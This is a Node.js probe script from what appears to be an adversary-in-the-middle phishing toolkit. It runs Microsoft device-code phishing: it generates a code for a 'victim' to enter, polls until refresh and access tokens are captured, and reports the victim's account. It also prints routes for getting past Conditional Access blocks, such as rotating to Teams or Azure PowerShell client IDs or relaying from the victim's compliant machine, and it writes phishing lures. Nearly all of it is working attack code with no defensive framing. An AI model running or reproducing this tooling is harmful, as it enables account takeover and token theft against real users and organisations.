'use strict';
// Live device-code probe for the operator.
//
// Begins a Microsoft device code, writes it to .tmp/dc-live-code.txt, and polls
// until either a token lands or a Conditional Access verdict is known.
//
// IMPORTANT: a device-state CA block is invisible to the poll - Microsoft keeps
// answering "authorization_pending / AADSTS70016" even after the victim hits the
// wall. So when you see the block page in the browser, press Enter here (type
// "flow" or "device" first to pick the subtype) and the probe records it.
//
// Env overrides, to test with your own app registration:
//   DC_MS_CLIENT_ID       Microsoft client_id (public client; no secret needed)
//   DC_MS_TENANT          Microsoft tenant segment (default: common)
//   DC_MS_CLIENT_SECRET   only for a confidential client
const fs = require('fs');
const path = require('path');
const { Engine } = require('../src/main/engine.js');
const APPDATA = process.env.APPDATA;

const CODE_FILE = path.join(__dirname, '..', '.tmp', 'dc-live-code.txt');
const MINUTES = Number(process.env.DC_MINUTES || 6);

(async () => {
  const dataDir = path.join(__dirname, '..', '.tmp', 'dc-live-data');
  fs.rmSync(dataDir, { recursive: true, force: true });
  fs.rmSync(CODE_FILE, { force: true });

  const engine = new Engine({
    root: path.resolve(__dirname, '..'), dataDir,
    certDir: path.join(APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: 'bobelocks.com', httpsPort: 9443, httpPort: 9080, openExternal: async () => {}
  });
  engine.on('log', (e) => {
    if (!/devicecode|poll:|dc:/.test(e.type || '')) return;
    if (/poll:pending/.test(e.type || '')) return; // healthy wait: skip the raw spam
    console.log('[log]', e.type, String(e.message || e.detail || '').slice(0, 140));
    if (e.error && e.error.raw) console.log('[raw]', String(e.error.raw).slice(0, 400));
  });
  await engine.start();

  if (process.env.DC_MS_CLIENT_ID) {
    const microsoft = { clientId: process.env.DC_MS_CLIENT_ID };
    if (process.env.DC_MS_TENANT) microsoft.tenant = process.env.DC_MS_TENANT;
    if (process.env.DC_MS_CLIENT_SECRET) microsoft.clientSecret = process.env.DC_MS_CLIENT_SECRET;
    engine.dcSaveConfig({ microsoft });
    console.log(`[cfg] microsoft client_id=${microsoft.clientId} tenant=${microsoft.tenant || 'common'}`);
  }

  const r = engine.dcBegin('microsoft', {});
  const sid = r.sessionId;

  let lastCode = null;
  const showCode = (s) => {
    if (!s || !s.userCode || s.userCode === lastCode) return;
    lastCode = s.userCode;
    const line = `${s.userCode} ${s.verificationShort || s.verificationUri || ''}`;
    fs.writeFileSync(CODE_FILE, line);
    console.log(`\n==================================================`);
    console.log(`  OPEN   https://login.microsoft.com/device`);
    console.log(`  ENTER  ${s.userCode}`);
    console.log(`==================================================\n`);
  };

  const printCa = (ca) => {
    const route = ca.requiresDevice
      ? 'AitM, or a PKCE redirect from the victim\'s compliant machine'
      : ca.subtype === 'CA_BLOCKED_FLOW'
        ? 'PKCE redirect, or rotate client_id (Teams / Outlook Mobile / Azure PowerShell)'
        : 'read the sign-in log Conditional Access tab before retrying';
    console.log('CA_BLOCKED', JSON.stringify({ subtype: ca.subtype, requiresDevice: ca.requiresDevice, code: ca.code, source: ca.source || 'poll' }));
    console.log('ROUTE', route);
    if (ca.detail) console.log('DETAIL', ca.detail);
    if (ca.raw) console.log('RAW', String(ca.raw).slice(0, 600));
    if (ca.victimCopy) console.log('VICTIM_COPY', ca.victimCopy);
    try { const l = engine.dcWriteLure(sid, {}); console.log('BLOCKED_LURE', l.filename || l.path); } catch (e) {}
  };

  process.stdin.setEncoding('utf8');
  process.stdin.resume();
  let typed = '';

  for (let i = 0; i < 30; i++) {
    showCode((engine.dcDescribe().sessions || []).find((x) => x.id === sid));
    if (lastCode) break;
    await new Promise((res) => setTimeout(res, 500));
  }

  console.log('When the browser shows the Conditional Access block page, press Enter here.');
  console.log('(Optionally type "flow" or "device" first to pick the subtype, then Enter.)');

  let lastStatus = 'pending';
  for (let i = 0; i < MINUTES * 60; i++) { // ~MINUTES
    await new Promise((res) => setTimeout(res, 1000));
    const s = (engine.dcDescribe().sessions || []).find((x) => x.id === sid);
    if (!s) continue;
    showCode(s);
    lastStatus = s.status;

    // Operator pressed Enter: record the verdict they read off the browser.
    const nl = typed.indexOf('\n');
    if (nl >= 0) {
      const line = typed.slice(0, nl).trim().toLowerCase();
      typed = typed.slice(nl + 1);
      const subtype = /flow/.test(line) ? 'CA_BLOCKED_FLOW'
        : /other|unknown/.test(line) ? 'CA_BLOCKED'
          : 'CA_REQUIRES_DEVICE';
      const detail = engine.dcMarkCa(sid, subtype, 'operator-recorded; poll stayed authorization_pending');
      printCa((detail && detail.ca) || { subtype, requiresDevice: subtype === 'CA_REQUIRES_DEVICE', code: 'AADSTS53003', source: 'operator' });
      break;
    }

    // Or the poll itself carried the block (auth-flow flavour does this).
    const ca = s.ca || (s.lastError && (s.lastError.subtype || s.lastError.code === 'AADSTS53003') ? {
      subtype: s.lastError.subtype || 'CA_BLOCKED',
      requiresDevice: Boolean(s.lastError.requiresDevice),
      code: s.lastError.code,
      detail: s.lastError.detail,
      victimCopy: s.lastError.victimCopy,
      raw: s.lastError.raw
    } : null);
    if (ca) { printCa(ca); break; }

    if (s.status === 'captured' || s.status === 'authorized' || s.upn) {
      console.log('AUTHORIZED', JSON.stringify({ upn: s.upn, score: s.score, status: s.status, refresh: s.hasRefreshToken, mail: s.hasAccessToken }));
      try { console.log('detail', JSON.stringify(engine.dcDetail(sid)).slice(0, 400)); } catch (e) {}
      break;
    }
    if (i % 30 === 0) console.log(`[${i}s] status=${s.status}`);
  }

  if (lastStatus === 'pending') {
    console.log('PENDING: nobody completed - OR the poll stayed silent on a device-state CA block (press Enter to record it).');
  }

  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
